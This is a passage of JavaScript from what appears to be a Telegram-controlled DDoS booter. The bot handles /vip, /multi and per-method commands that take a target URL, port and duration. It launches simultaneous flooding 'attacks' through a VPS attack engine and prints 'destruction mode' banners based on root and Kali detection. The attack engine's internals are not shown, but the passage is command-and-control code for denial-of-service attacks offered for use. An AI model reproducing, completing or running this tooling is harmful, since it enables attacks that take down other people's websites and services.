          await bot.sendMessage(chatId, "Usage: /vip <url> <time>");
          return;
        }
        await vpsCommandHandler.handleVipAttack(userId, chatId, inputs[1], inputs[2]);
        break;
        
      case '/multi':
        if (inputs.length < 4) {
          await bot.sendMessage(chatId, "Usage: /multi <url> <time> <method1,method2,...>");
          return;
        }
        const methods = inputs[3].split(',').map(m => m.trim().toLowerCase());
        const result = await vpsAttackEngine.executeSimultaneousAttack(inputs[1], inputs[2], methods, userId, chatId);
        await bot.sendMessage(chatId, `✅ VPS MULTI ATTACK: ${result.launched}/${result.totalMethods} launched | Power: ${result.totalPower}x`);
        break;
        
      default:
        if (config.validMethods.includes(command.replace('/', '').toLowerCase())) {
          if (inputs.length < 4) {
            await bot.sendMessage(chatId, "Usage: /method <url> <port> <time>");
            return;
          }
          await vpsCommandHandler.handleAttack(userId, chatId, command.replace('/', ''), inputs[1], inputs[2], inputs[3]);
        }
        break;
    }
  } catch (err) {
    console.log(colors.red('VPS PROCESSOR ERROR:'), err.message);
    await bot.sendMessage(chatId, '❌ VPS SYSTEM ERROR - TRY AGAIN');
  }
});

// VPS SYSTEM INITIALIZATION
loader.loadConfig();
loader.loadUserData();
loader.loadKeysData();

// OPTIMIZE VPS ON STARTUP
if (isRootUser) {
  vpsAttackEngine.optimizeVPS();
}

console.log(colors.magenta(`
╔══════════════════════════════════════════════════════════╗
║                  VPS ULTIMATE SYSTEM ONLINE             ║  
║                   POWER LEVEL: ${powerMultiplier}x${powerMultiplier < 10 ? ' ' : ''}                  ║
╚══════════════════════════════════════════════════════════╝
`));
console.log(colors.cyan(`🏠 Hostname: ${vpsInfo.hostname}`));
console.log(colors.cyan(`🔧 Platform: ${vpsInfo.platform} ${vpsInfo.arch}`));
console.log(colors.cyan(`💾 Memory: ${vpsInfo.totalMemory} | CPUs: ${vpsInfo.cpus}`));
console.log(colors.cyan(`💥 Power Multiplier: ${powerMultiplier}x`));

if (isRootUser && isVPS && isKali) {
  console.log(colors.red(`☢️  MAXIMUM DESTRUCTION MODE: KALI ROOT VPS DETECTED`));
} else if (isRootUser && isVPS) {
  console.log(colors.yellow(`⚡ HIGH POWER MODE: ROOT VPS DETECTED`));
} else if (isRootUser) {
  console.log(colors.green(`💪 MEDIUM POWER: ROOT ACCESS DETECTED`));
} else {
  console.log(colors.blue(`🔰 NORMAL POWER: USER MODE`));
}

console.log(colors.green(`🎯 VIP Methods: ${config.vipMethods.length} methods`));
console.log(colors.green(`💥 SIMUL Methods: ${config.simulMethods.length} methods`));
console.log(colors.green(`🔄 Max Concurrent: ${config.simultaneousAttacks.maxConcurrent} attacks`));